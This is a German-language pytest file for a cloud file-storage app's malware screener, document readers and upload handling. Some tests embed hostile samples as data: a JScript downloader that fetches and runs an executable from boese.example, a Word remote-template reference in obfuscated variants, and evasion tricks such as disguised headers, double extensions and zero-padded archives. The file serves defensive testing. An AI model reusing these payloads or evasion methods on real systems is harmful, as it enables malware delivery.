"""1.0.1: Was die Fehlersuche vor Weihnachten 2026 gefunden hat. Jeder Test scheiterte vorher."""

from __future__ import annotations

import base64
import bz2
import io
import lzma
import re
import struct
import tarfile
import threading
import time
import zipfile
import zlib
from pathlib import Path
from typing import Any

import pytest

from drive import ablage, aiguard, arten, assistent, clamav, lesen
from tests.conftest import Geraet
from tests.test_aiguard import PE, stufe, zipp

LADER = (b"var s=new ActiveXObject('WScript.Shell');var x=new ActiveXObject('MSXML2.XMLHTTP');"
         b"x.open('GET','http://boese.example/a.exe',false);s.Run('a.exe');")


# -- Ai-guard: Wege daran vorbei ------------------------------------------------------------------

@pytest.mark.parametrize("anfang", [b"GIF89a=1;", b"BM=1;", b"ID3=1;", b"//%PDF-1.7\n", b"OggS=1;",
                                    b"RIFF1234WAVE=1;", b"1234ftyp;", b"{\\rtf=1;"])
def test_a_script_that_starts_like_a_picture_is_still_a_script(anfang: bytes) -> None:
    """Windows startet "rechnung.js" nach der Endung. Ai-guard sah nur die ersten Bytes."""
    assert stufe("rechnung.js", anfang + LADER) == aiguard.GEFAHR


@pytest.mark.parametrize("vorn", [b"x", b"GIF89a" + b"\0" * 50])
def test_a_zip_with_something_in_front_is_opened(vorn: bytes) -> None:
    assert stufe("fotos.zip", vorn + zipp({"urlaub.jpg.exe": PE})) == aiguard.GEFAHR
    assert stufe("brief.docx", vorn + zipp({"[Content_Types].xml": b"<T/>", "x.pdf.exe": PE})
                 ) == aiguard.GEFAHR


def _tar(name: str, inhalt: bytes, art: Any) -> bytes:
    puffer = io.BytesIO()
    with tarfile.open(fileobj=puffer, mode=art) as t:
        eintrag = tarfile.TarInfo(name)
        eintrag.size = len(inhalt)
        t.addfile(eintrag, io.BytesIO(inhalt))
    return puffer.getvalue()


@pytest.mark.parametrize(("name", "daten"), [
    ("fotos.tar.bz2", _tar("foto.pdf.exe", PE, "w:bz2")),
    ("fotos.tar.xz", _tar("foto.pdf.exe", PE, "w:xz")),
    ("fotos.dat", _tar("foto.pdf.exe", PE, "w")),
    ("foto.pdf.exe.bz2", bz2.compress(PE)), ("foto.pdf.exe.xz", lzma.compress(PE)),
])
def test_more_archives_are_opened(name: str, daten: bytes) -> None:
    assert stufe(name, daten) == aiguard.GEFAHR


@pytest.mark.parametrize("daten", [b"MSCF" + b"\0" * 200, b"\x28\xb5\x2f\xfd" + b"\0" * 200,
                                   b"1234567**ACE**" + b"\0" * 200])
def test_archives_nobody_can_open_get_a_warning(daten: bytes) -> None:
    fund = aiguard.pruefen("fotos.bin", daten)
    assert fund.stufe == aiguard.VORSICHT and "nicht hineinsehen" in fund.gruende[0]


def test_a_huge_file_in_an_archive_is_not_skipped_in_silence(
        monkeypatch: pytest.MonkeyPatch) -> None:
    """Mit Nullen aufgeblasen passt ein Programm von 61 MB in ein tar.gz von 60 KB."""
    monkeypatch.setattr(aiguard, "MAX_EINTRAG", 1_000_000)
    gross = PE + b"\0" * 1_100_000
    assert stufe("fotos.tar.gz", _tar("foto.pdf.exe", gross, "w:gz")) == aiguard.GEFAHR
    fund = aiguard.pruefen("fotos.tar.gz", _tar("film.bin", gross, "w:gz"))
    assert fund.stufe == aiguard.VORSICHT and "zu groß" in " ".join(fund.gruende)
    assert stufe("fotos.zip", zipp({"foto.pdf.exe": gross})) == aiguard.GEFAHR


def test_renaming_never_makes_a_script_out_of_text(tablet: Geraet) -> None:
    """Ohne Endung ist es Text. Als "rechnung.js" waere es nie geprueft worden, aber teilbar."""
    kennung = tablet.hoch("rechnung", LADER)["id"]
    for name in ("rechnung.js", "rechnung.pdf.bat", "seite.html"):
        antwort = tablet.json("POST", "/api/dateien",
                              {"tat": "umbenennen", "id": kennung, "name": name})
        assert tablet.status == 409 and "nicht geprüft" in antwort["fehler"]
    antwort = tablet.json("POST", "/api/dateien",
                          {"tat": "umbenennen", "id": kennung, "name": "Notiz.txt"})
    assert antwort == {"name": "Notiz.txt"}


VORLAGE = ('<?xml version="1.0"?><Relationships><Relationship Id="a" Type="http://schemas.openxml'
           'formats.org/officeDocument/2006/relationships/attachedTemplate" '
           'Target="http://boese.example/t.dotm" TargetMode="External"/></Relationships>')


@pytest.mark.parametrize("bezug", [
    VORLAGE.replace('"', "'").encode(), VORLAGE.replace("External", "&#69;xternal").encode(),
    VORLAGE.replace("<Relationship ", "<r:Relationship ").encode(), VORLAGE.encode("utf-16"),
    VORLAGE.replace("attachedTemplate", "attached&#84;emplate").encode(),
], ids=["einfache Zeichen", "Entity", "Namensraum", "utf-16", "Entity im Typ"])
def test_a_template_from_the_net_is_found_however_it_is_written(bezug: bytes) -> None:
    daten = zipp({"[Content_Types].xml": b"<Types/>", "word/document.xml": b"<w/>",
                  "word/_rels/settings.xml.rels": bezug})
    assert stufe("brief.docx", daten) == aiguard.GEFAHR


def test_modern_mac_programs_and_mhtml_are_known() -> None:
    assert arten.erkannt(b"\xca\xfe\xba\xbe\0\0\0\2" + b"\0" * 50) == "mac"
    assert arten.erkannt(b"\xca\xfe\xba\xbe\0\0\0\x3d" + b"\0" * 50) == ""  # eine Java-Klasse
    assert stufe("rechnung", b"\xca\xfe\xba\xbe\0\0\0\2" + b"\0" * 50) == aiguard.VORSICHT
    seite = b"From: x\r\n\r\n<script>URL.createObjectURL(b);var a='TVqQ" + b"A" * 300 + b"'"
    assert stufe("rechnung.mhtml", seite) == aiguard.GEFAHR


def _packen(inhalt: bytes) -> bytes:
    return b"%PDF-1.7\n1 0 obj<</Type/ObjStm/Filter/FlateDecode>>stream\r\n" + inhalt


def test_a_pdf_with_a_wrong_checksum_hides_nothing() -> None:
    """PDF-Programme lesen solche Stroeme trotzdem. Ai-guard warf sie weg."""
    boese = zlib.compress(b"<</S/Launch/F(x.exe)>>")
    assert stufe("a.pdf", _packen(boese[:-4] + b"\0\0\0\0")) == aiguard.GEFAHR
    packer = zlib.compressobj()
    offen = packer.compress(b"<</S/Launch/F(x.exe)>>") + packer.flush(zlib.Z_SYNC_FLUSH)
    assert stufe("a.pdf", _packen(offen + b"\xff" * 40)) == aiguard.GEFAHR


@pytest.mark.parametrize(("name", "daten"), [
    ("a.pdf", b"%PDF-1.7\n" + b"/ObjStm stream\nx" * 125_000),
    ("a.pdf", b"%PDF-1.7\n" + b"/ObjStm stream\nx\x9c\xff\xff" * 105_000),
    ("a.doc", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x01\x08\xb0\x00Attribut" * 250_000),
], ids=["PDF nur Marken", "PDF kaputte Stroeme", "Word viele Makros"])
def test_a_small_file_does_not_stop_the_check(name: str, daten: bytes) -> None:
    """Rund 2 MB, gebaut zum Aufhalten: vorher Minuten bis Stunden, und alle anderen warteten."""
    beginn = time.monotonic()
    aiguard.pruefen(name, daten)
    assert time.monotonic() - beginn < 6


def test_the_check_ends_after_a_while(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(aiguard, "GEDULD", -1.0)
    fund = aiguard.pruefen("a.zip", zipp({"a.txt": b"harmlos"}))
    assert fund.stufe == aiguard.VORSICHT and "nicht ganz prüfen" in fund.gruende[0]


def test_clamav_says_when_it_stopped_early(monkeypatch: pytest.MonkeyPatch) -> None:
    """Ohne AlertExceedsMax meldet clamd "OK", wenn es an seinen Grenzen aufhoert. Mit ClamAV 1.5.5
    nachgemessen: Der Virus im 5.100. Anhang einer Mail galt als sauber."""
    zeilen = (Path(__file__).parents[1] / "clamav/clamd.conf").read_text().splitlines()
    assert "AlertExceedsMax yes" in zeilen
    monkeypatch.setenv("CLAMAV_URL", "http://clamav.test")
    monkeypatch.setattr(clamav, "pruefen", lambda *a: (
        "fund", "Heuristics.Limits.Exceeded.MaxFiles", "2026-12-22"))
    fund = aiguard.pruefen("post.eml", b"From: a@b.c\n\nHallo")
    aiguard.mit_clamav(fund, "0" * 24, {"pruef": []}, b"x")
    assert fund.stufe == aiguard.VORSICHT and "nicht ganz prüfen" in fund.gruende[0]


# -- Arten und Namen ------------------------------------------------------------------------------

WEBP = b"RIFF\x24\0\0\0WEBPVP8L" + b"\0" * 40


def test_a_picture_with_the_wrong_ending_is_just_a_picture(tablet: Geraet) -> None:
    """Viele ".jpg" aus dem Netz sind WebP. Das galt als verdaechtig und liess sich nicht teilen."""
    kennung = tablet.hoch("urlaub.jpg", WEBP)["id"]
    datei = tablet.liste()["dateien"][0]
    assert datei["schutz"]["stufe"] == "sauber" and datei["teilbar"] and datei["ansehbar"]
    tablet.ruf("GET", f"/api/datei/{kennung}?zeigen=1")
    assert tablet.kopf["content-type"] == "image/webp"
    # Ein Programm oder ein Text mit der Endung .jpg bleibt verdaechtig.
    assert stufe("urlaub.jpg", PE) == aiguard.GEFAHR
    assert stufe("urlaub.jpg", b"Hallo Welt") == aiguard.VORSICHT


def test_a_text_that_starts_with_bm_is_no_picture() -> None:
    dok = lesen.oeffnen("notiz.txt", b"BMW zur Werkstatt bringen, Termin am Montag um 9 Uhr.")
    assert dok.was == "Textdatei" and "Werkstatt" in dok.text
    kopf = b"BM" + struct.pack("<IHHI", 200, 0, 0, 54) + struct.pack("<Iii", 40, 3, 2) + b"\0" * 90
    assert lesen.oeffnen("a.bmp", kopf).was == "Bild (BMP)"


@pytest.mark.parametrize(("name", "stamm", "ende"), [
    ("Foto.jpg", "Foto", ".jpg"), ("Scan Nr. 5", "Scan Nr. 5", ""), ("a.tar.gz", "a.tar", ".gz"),
    ("Version 1.2", "Version 1.2", ""), ("Film.7z", "Film", ".7z"), (".profil", ".profil", ""),
    ("Brief an Dr. Meier", "Brief an Dr. Meier", ""),
    ("x.settingcontent-ms", "x", ".settingcontent-ms"),
])
def test_not_every_dot_starts_an_ending(name: str, stamm: str, ende: str) -> None:
    assert arten.teile(name) == (stamm, ende)


def test_a_dot_in_a_name_survives_renaming_and_copies(tablet: Geraet) -> None:
    for _ in range(2):
        tablet.hoch("Scan Nr. 5", b"abc")
    dateien = {d["name"]: d["id"] for d in tablet.liste()["dateien"]}
    assert set(dateien) == {"Scan Nr. 5", "Scan Nr. 5 (2)"}
    antwort = tablet.json("POST", "/api/dateien", {"tat": "umbenennen", "name": "Brief",
                                                   "id": dateien["Scan Nr. 5"]})
    assert antwort == {"name": "Brief"}


# -- Dokumente lesen ------------------------------------------------------------------------------

@pytest.mark.parametrize(("rtf", "text"), [
    (rb"{\rtf1\ansi\uc1 M\u252\'fcller f\u252\'fcr 10\~km}", "Müller für 10 km"),
    (rb"{\rtf1\ansi\uc0 M\u252 ller {\uc2 Stra\u223\'dfxe} \uc1 Gr\u252?n}", "Müller Straße Grün"),
    (rb"{\rtf1\ansi Hallo \u-10179?\u-8704? Welt}", "Hallo 😀 Welt"),
    (rb"{\rtf1\ansi\ansicpg1251 \'cf\'f0\'e8\'e2\'e5\'f2}", "Привет"),
    (rb"{\rtf1\ansi A \endash  B \rquote s{\*\generator x;} Haus}", "A – B ’s Haus"),
], ids=["LibreOffice", "uc", "Emoji", "Kyrillisch", "Zeichenwoerter"])
def test_rtf_text_comes_out_as_written(rtf: bytes, text: str) -> None:
    assert " ".join(lesen.oeffnen("brief.rtf", rtf).text.split()) == text


@pytest.mark.parametrize("daten", [
    rb"{\rtf1\ansi Halbes Emoji \u-10179? im Text}", b'{"\\ud83d": "halbes Emoji im Namen"}',
])
def test_half_an_emoji_in_a_file_does_not_break_the_answer(tablet: Geraet, daten: bytes) -> None:
    name = "a.rtf" if daten.startswith(b"{\\rtf") else "a.json"
    kennung = tablet.hoch(name, daten)["id"]
    assert tablet.json("POST", "/api/lesen", {"id": kennung})["bloecke"] and tablet.status == 200


@pytest.mark.parametrize("alphabet", ["iso-8859-8-i", "x-unbekannt", "\"\"", "utf-8"])
def test_a_mail_with_an_unknown_alphabet_is_readable(alphabet: str) -> None:
    kopf = f"From: a@b.c\nSubject: Fest\nContent-Type: text/plain; charset={alphabet}\n\n"
    assert "Das Fest beginnt um acht." in lesen.oeffnen(
        "a.eml", kopf.encode() + b"Das Fest beginnt um acht.").text


@pytest.mark.parametrize("seite", [
    "<html><head><title>T</title><body><p>Hier steht der Text.</p></body></html>",
    "<!doctype html><head><meta charset=utf-8><title>T</title><p>Hier steht der Text.",
])
def test_html_may_leave_out_the_end_of_the_head(seite: str) -> None:
    dok = lesen.oeffnen("a.html", seite.encode())
    assert dok.text == "Hier steht der Text." and ("Titel", "T") in dok.fakten


def test_one_broken_byte_does_not_garble_the_umlauts() -> None:
    text = "Grüße aus München, schöne Straße. " * 3
    assert "Grüße aus München" in lesen.oeffnen("a.txt", text.encode() + b"\xff").text
    assert "Grüße aus München" in lesen.oeffnen("a.txt", text.encode("cp1252")).text


def test_a_text_box_in_word_counts_once() -> None:
    """Word speichert ein Textfeld doppelt (neu und fuer alte Programme) und mitten im Absatz."""
    feld = "<w:txbxContent><w:p><w:r><w:t>Im Textfeld</w:t></w:r></w:p></w:txbxContent>"
    xml = ('<w:document xmlns:w="w" xmlns:mc="mc"><w:body><w:p><w:r><w:t>Vorn und</w:t></w:r><w:r>'
           f"<mc:AlternateContent><mc:Choice>{feld}</mc:Choice><mc:Fallback>{feld}</mc:Fallback>"
           "</mc:AlternateContent></w:r><w:r><w:tab/><w:t>hinten</w:t></w:r></w:p></w:body>"
           "</w:document>")
    dok = lesen.oeffnen("a.docx", zipp({"word/document.xml": xml.encode()}))
    assert dok.text.split("\n") == ["Vorn und hinten", "Im Textfeld"]


NS = 'xmlns:office="o" xmlns:table="t" xmlns:text="x"'


def test_equal_neighbours_in_an_open_office_table_stay_in_their_columns() -> None:
    def zelle(text: str, mal: int = 1, art: str = "table-cell") -> str:
        innen = f"<text:p>{text}</text:p>" if text else ""
        return f'<table:{art} table:number-columns-repeated="{mal}">{innen}</table:{art}>'
    xml = (f'<office:document {NS}><table:table table:name="B">'
           f"<table:table-row>{zelle('Was')}{zelle('Jan')}{zelle('Feb')}{zelle('Summe')}"
           f'{zelle("", 16000)}</table:table-row>'
           f"<table:table-row>{zelle('Miete')}{zelle('500', 2)}{zelle('1000')}</table:table-row>"
           f'<table:table-row table:number-rows-repeated="2">{zelle("Rest")}'
           f'{zelle("", 1, "covered-table-cell")}{zelle("")}{zelle("7")}</table:table-row>'
           f'<table:table-row table:number-rows-repeated="1000000">{zelle("", 16384)}'
           "</table:table-row></table:table></office:document>")
    dok = lesen.oeffnen("a.ods", zipp({"mimetype": b"x", "content.xml": xml.encode()}))
    assert dok.tabelle == [("B", [["Was", "Jan", "Feb", "Summe"], ["Miete", "500", "500", "1000"],
                                  ["Rest", "", "", "7"], ["Rest", "", "", "7"]])]


def test_open_office_text_keeps_gaps_and_footnotes_apart() -> None:
    xml = (f"<office:document {NS}><text:p>Name:<text:tab/>Müller<text:s/>GmbH<text:note>"
           "<text:note-body><text:p>Fußnote</text:p></text:note-body></text:note> zahlt</text:p>"
           "</office:document>")
    dok = lesen.oeffnen("a.odt", zipp({"mimetype": b"x", "content.xml": xml.encode()}))
    assert dok.text.split("\n") == ["Name: Müller GmbH zahlt", "Fußnote"]


def test_chapters_follow_the_book_not_the_archive() -> None:
    def kapitel(n: int) -> bytes:
        return f"<html><body><p>Das Kapitel {n} erzählt etwas.</p></body></html>".encode()
    teile = "".join(f'<item id="{i}" href="t/{weg}.xhtml"/>' for i, weg in (
        ("a", "k1"), ("b", "k%202"), ("c", "k10"), ("n", "inhalt")))
    paket = (f"<package><manifest>{teile}</manifest><spine>"
             + "".join(f'<itemref idref="{i}"/>' for i in "abc") + "</spine></package>")
    dok = lesen.oeffnen("a.epub", zipp({
        "mimetype": b"application/epub+zip", "OPS/t/inhalt.xhtml": b"<p>Inhalt des Buches</p>",
        "META-INF/container.xml": b'<c><rootfile full-path="OPS/b.opf"/></c>',
        "OPS/b.opf": paket.encode(), "OPS/t/k1.xhtml": kapitel(1), "OPS/t/k10.xhtml": kapitel(10),
        "OPS/t/k 2.xhtml": kapitel(2)}))
    assert [t.split()[2] for _, t in dok.abschnitte] == ["1", "2", "10"]


def test_slides_follow_the_talk_not_the_file_names() -> None:
    from pptx import Presentation

    vortrag = Presentation()
    for text in ("erste", "zweite", "dritte"):
        folie = vortrag.slides.add_slide(vortrag.slide_layouts[5])
        folie.shapes.title.text = text
    reihe = vortrag.slides._sldIdLst
    reihe.insert(0, reihe[2])  # die dritte Folie nach vorn ziehen
    puffer = io.BytesIO()
    vortrag.save(puffer)
    dok = lesen.oeffnen("a.pptx", puffer.getvalue())
    assert [t for _, t in dok.abschnitte] == ["dritte", "erste", "zweite"]


def test_excel_numbers_look_and_add_up_like_in_excel() -> None:
    import openpyxl

    mappe = openpyxl.Workbook()
    for zeile in (["Teil", "Kilo", "Preis", "Da"], ["A", 0.125, 19.989999999999998, True],
                  ["B", 0.375, 1234567.5, False], ["C", 1e-05, 3, True]):
        mappe.active.append(zeile)
    puffer = io.BytesIO()
    mappe.save(puffer)
    dok = lesen.oeffnen("a.xlsx", puffer.getvalue())
    assert dok.tabelle[0][1][1:] == [["A", "0,125", "19,99", "WAHR"],
                                     ["B", "0,375", "1234567,5", "FALSCH"],
                                     ["C", "0,00001", "3", "WAHR"]]
    bloecke = assistent.zusammenfassen("a.xlsx", dok, "max", 1)["bloecke"]
    paare = dict(next(b for b in bloecke if b["art"] == "paare")["paare"])
    assert paare["Kilo"].startswith("Summe 0,5 ")  # vorher 500, tausendmal zu viel


@pytest.mark.parametrize(("dreh", "masse", "lage"), [
    (6, "3024 × 4032", "hochkant"), (1, "4032 × 3024", "quer"), (0, "4032 × 3024", "quer")])
@pytest.mark.parametrize("reihe", ["<", ">"])
def test_a_phone_photo_knows_how_it_was_held(dreh: int, masse: str, lage: str, reihe: str) -> None:
    tafel = struct.pack(reihe + "HHIHxx", 274, 3, 1, dreh)
    exif = b"Exif\0\0" + (b"II*\0" if reihe == "<" else b"MM\0*") + struct.pack(
        reihe + "IH", 8, 1) + tafel + b"\0" * 4
    angaben = b"\xff\xe1" + struct.pack(">H", len(exif) + 2) + exif if dreh else b""
    foto = (b"\xff\xd8" + angaben + b"\xff\xc0" + struct.pack(">HBHH", 11, 8, 3024, 4032)
            + b"\0" * 20)
    fakten = dict(lesen.oeffnen("a.jpg", foto).fakten)
    assert (fakten["Maße"], fakten["Lage"]) == (masse + " Pixel", lage)


@pytest.mark.parametrize(("name", "daten"), [
    ("protokoll.txt", b"das ist eine ganz normale zeile ohne leerzeile danach, sie geht weiter\n"
     * 14_000),
    ("notizen.md", b"[" * 400_000), ("notizen.md", b"![a](" * 80_000),
    ("a.docx", zipp({"word/document.xml": b"<d>" + b"<p>" * 20_000 + b"<t>x</t>" + b"</p>" * 20_000
                     + b"</d>"})),
    ("a.odt", zipp({"mimetype": b"x", "content.xml": b"<d>" + b"<p>" * 20_000 + b"x" + b"</p>"
                    * 20_000 + b"</d>"})),
], ids=["Text ohne Leerzeilen", "Klammern", "halbe Links", "Word", "OpenOffice"])
def test_reading_never_takes_minutes(name: str, daten: bytes) -> None:
    """1 MB Text ohne Leerzeile brauchte eine Minute, 5 MB fast eine halbe Stunde."""
    beginn = time.monotonic()
    assert lesen.oeffnen(name, daten).text
    assert time.monotonic() - beginn < 5


def test_a_cell_with_an_endless_name_costs_nothing() -> None:
    blatt = b'<s><row><c r="' + b"A" * 300_000 + b'1"><v>1</v></c><c r="B1"><v>2</v></c></row></s>'
    beginn = time.monotonic()
    with pytest.raises(lesen.NichtLesbar):
        lesen.oeffnen("a.xlsx", zipp({
            "xl/workbook.xml": b'<w xmlns:r="r"><sheet name="a" r:id="x"/></w>',
            "xl/_rels/workbook.xml.rels": b'<R><r Id="x" Target="worksheets/a.xml"/></R>',
            "xl/worksheets/a.xml": blatt}))
    assert time.monotonic() - beginn < 2


def test_very_long_texts_say_that_only_the_start_counts(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(assistent, "MAX_GELESEN", 2000)
    dok = lesen.oeffnen("a.txt", "Die Miete beträgt am Anfang 500 Euro im Monat. ".encode() * 100)
    for bloecke in (assistent.zusammenfassen("a.txt", dok, "max", 1)["bloecke"],
                    assistent.antworten(dok, "max", "Zebra Wüste")["bloecke"]):
        assert any("nur den Anfang" in b.get("text", "") for b in bloecke)


@pytest.mark.parametrize("name", ["a.gz", "a.tar.xz"])
def test_archives_are_not_called_videos(name: str) -> None:
    daten = lzma.compress(b"x" * 99) if name.endswith("xz") else b"\x1f\x8b\x08" + b"\0" * 40
    with pytest.raises(lesen.NichtLesbar, match="Archiv"):
        lesen.oeffnen(name, daten)


# -- Hochladen ------------------------------------------------------------------------------------

def _hochgeladen(geraet: Geraet, inhalt: bytes) -> str:
    start = geraet.json("POST", "/api/hochladen/start", {"name": "a.txt", "groesse": len(inhalt)})
    geraet.ruf("PUT", "/api/hochladen/teil?n=0", roh=inhalt, x_marke=start["marke"])
    return str(start["marke"])


@pytest.mark.parametrize("zweiter", ["abbruch", "fertig"])
def test_asking_again_during_the_check_does_not_lose_the_file(
        tablet: Geraet, monkeypatch: pytest.MonkeyPatch, zweiter: str) -> None:
    """Funkloch waehrend der Pruefung: Das Handy bricht ab oder fragt nach, der Server prueft noch.
    Vorher stand die Datei danach in der Liste, aber ihre Teile waren geloescht."""
    marke = _hochgeladen(tablet, b"wichtig")
    prueft, weiter = threading.Event(), threading.Event()
    echt = aiguard.pruefen

    def langsam(*a: Any, **k: Any) -> aiguard.Fund:
        prueft.set()
        weiter.wait(10)
        return echt(*a, **k)
    monkeypatch.setattr(aiguard, "pruefen", langsam)
    ergebnis: dict[str, Any] = {}
    wer = tablet.wer
    erster = threading.Thread(target=lambda: ergebnis.update(
        a=ablage.hochladen_fertig(wer, marke)))
    erster.start()
    assert prueft.wait(10)
    nochmal = threading.Thread(target=lambda: ergebnis.update(b=(
        ablage.hochladen_abbruch if zweiter == "abbruch" else ablage.hochladen_fertig)(wer, marke)))
    nochmal.start()
    nochmal.join(0.5)
    weiter.set()
    erster.join(10)
    nochmal.join(10)
    assert "a" in ergebnis and "b" in ergebnis
    ablage._ZULETZT.clear()
    assert tablet.ruf("GET", f"/api/datei/{ergebnis['a']['id']}") == b"wichtig"


def test_a_failed_second_try_leaves_the_finished_file_alone(
        tablet: Geraet, monkeypatch: pytest.MonkeyPatch) -> None:
    """Ein anderer Server war schneller, und hier ist gerade der Monat aufgebraucht."""
    marke = _hochgeladen(tablet, b"wichtig")
    wer = tablet.wer
    vorher = ablage.laden(wer)
    kennung = ablage.hochladen_fertig(wer, marke)["id"]
    echt = ablage.aendern
    with monkeypatch.context() as m:
        m.setattr(ablage, "laden", lambda w: vorher)

        def voll(*a: Any, **k: Any) -> None:
            raise ablage.Aufgebraucht("Für 30 Tage ist nichts mehr übrig.")
        m.setattr(ablage, "aendern", voll)
        with pytest.raises(ablage.Fehler):
            ablage.hochladen_fertig(wer, marke)
    assert ablage.aendern is echt
    assert tablet.ruf("GET", f"/api/datei/{kennung}") == b"wichtig"


# -- Anfragen -------------------------------------------------------------------------------------

def test_half_an_emoji_in_a_name_or_password_is_no_crash(tablet: Geraet, frisch: Geraet) -> None:
    """So etwas entsteht, wenn ein Geraet einen Text mitten im Zeichen kuerzt."""
    antwort = tablet.json("POST", "/api/ordner", roh=b'{"tat": "neu", "name": "Urlaub \\ud83d"}')
    assert tablet.status == 200 and antwort["id"]
    assert tablet.liste()["ordner"][0]["name"] == "Urlaub"
    anmeldung = b'{"name": "Mia", "passwort": "Blaue Wellen 7\\ud83d"}'
    frisch.ruf("POST", "/api/registrieren", roh=anmeldung)
    assert frisch.status == 200
    Geraet().ruf("POST", "/api/anmelden", roh=anmeldung)
    andere = Geraet()
    andere.ruf("POST", "/api/anmelden", roh=anmeldung)
    assert andere.status == 200


@pytest.mark.parametrize("herkunft", ["http://[", "https://[::1", "http://a]b/"])
def test_a_broken_origin_is_refused_not_a_crash(tablet: Geraet, herkunft: str) -> None:
    tablet.ruf("POST", "/api/ordner", {"tat": "neu", "name": "x"}, origin=herkunft)
    assert tablet.status == 403


@pytest.mark.parametrize("fremd", ['foo={"a":1,"b":[1,2]}', "nur_name", "user=J\xf6rg", 'q=a"b'])
def test_a_foreign_cookie_does_not_sign_anyone_out(tablet: Geraet, fremd: str) -> None:
    """Stand davor ein Cookie, den Python nicht versteht, galt man als abgemeldet."""
    tablet.keks = f"{fremd}; {tablet.keks}; noch={fremd}"
    tablet.liste()
    assert tablet.status == 200


def test_the_preview_may_still_be_webp(tablet: Geraet) -> None:
    kennung = tablet.hoch("a.jpg", WEBP, bild=base64.b64encode(WEBP).decode())["id"]
    tablet.ruf("GET", f"/api/vorschau/{kennung}")
    assert tablet.kopf["content-type"] == "image/webp"


def test_a_zip_without_anything_wrong_stays_clean() -> None:
    """Gegenprobe: Die neuen Regeln schlagen bei Normalem nicht an."""
    puffer = io.BytesIO()
    with zipfile.ZipFile(puffer, "w") as z:
        z.writestr("a.txt", "Hallo")
    for name, daten in (("a.zip", puffer.getvalue()), ("a.txt", b"PK ist eine Abkuerzung."),
                        ("a.tar.xz", _tar("a.txt", b"Hallo", "w:xz")), ("a.bin", b"\0" * 5000),
                        ("a.txt.bz2", bz2.compress(b"Hallo")), ("a.pdf", _packen(zlib.compress(
                            b"<</Type/Page>>")))):
        assert stufe(name, daten) == aiguard.SAUBER, name


# -- Mail-Dateien ----------------------------------------------------------------------------------

def _mail(kopf: bytes, rumpf: bytes = b"Hallo") -> bytes:
    return b"From: a@example.org\r\n" + kopf + b"\r\n\r\n" + rumpf


@pytest.mark.parametrize("mail", [
    _mail(b"Content-Type: text/plain; " + b"a=b; " * 60_000),
    _mail(b"To: " + b"a@example.org, " * 20_000),
    _mail(b"Subject: " + b"=?utf-8?b?YWJj?= " * 20_000),
    _mail(b"Content-Type: text/plain; charset=punycode",
          b"a" * 300_000 + b"-" + b"b9" * 150_000),
], ids=["typ", "empfaenger", "betreff", "punycode"])
def test_a_hostile_mail_does_not_stop_the_server(mail: bytes) -> None:
    """300 KB Kopfzeile brauchten fast eine Minute, und es wuchs mit dem Quadrat."""
    beginn = time.monotonic()
    assert lesen.oeffnen("mail.eml", mail).text
    assert time.monotonic() - beginn < 3


def test_an_old_web_page_names_its_alphabet_itself() -> None:
    seite = '<html><head><meta charset="iso-8859-2"><title>Łódź</title></head><body><p>Żółw</p>'
    assert "Żółw" in lesen.oeffnen("alt.html", seite.encode("iso8859-2")).text
    # In einer Textdatei ist dieselbe Zeile nur ein Beispiel.
    text = 'So geht es: <meta charset="iso-8859-1">. Schöne Grüße.'
    assert lesen.oeffnen("notiz.txt", text.encode()).text == text


def test_no_field_makes_the_iphone_zoom_in() -> None:
    """Unter 16 px (1rem) vergroessert Safari beim Antippen eines Feldes die ganze Seite."""
    stil = (Path(ablage.__file__).parent / "web" / "app.css").read_text("utf-8")
    regeln = re.findall(r"([^{}]*\b(?:input|select|textarea)\b[^{}]*)\{([^}]*)\}", stil)
    groessen = {wahl.strip()[-40:]: float(zahl) for wahl, inhalt in regeln
                for zahl in re.findall(r"font-size:\s*([\d.]+)rem", inhalt)}
    assert groessen and min(groessen.values()) >= 1, groessen
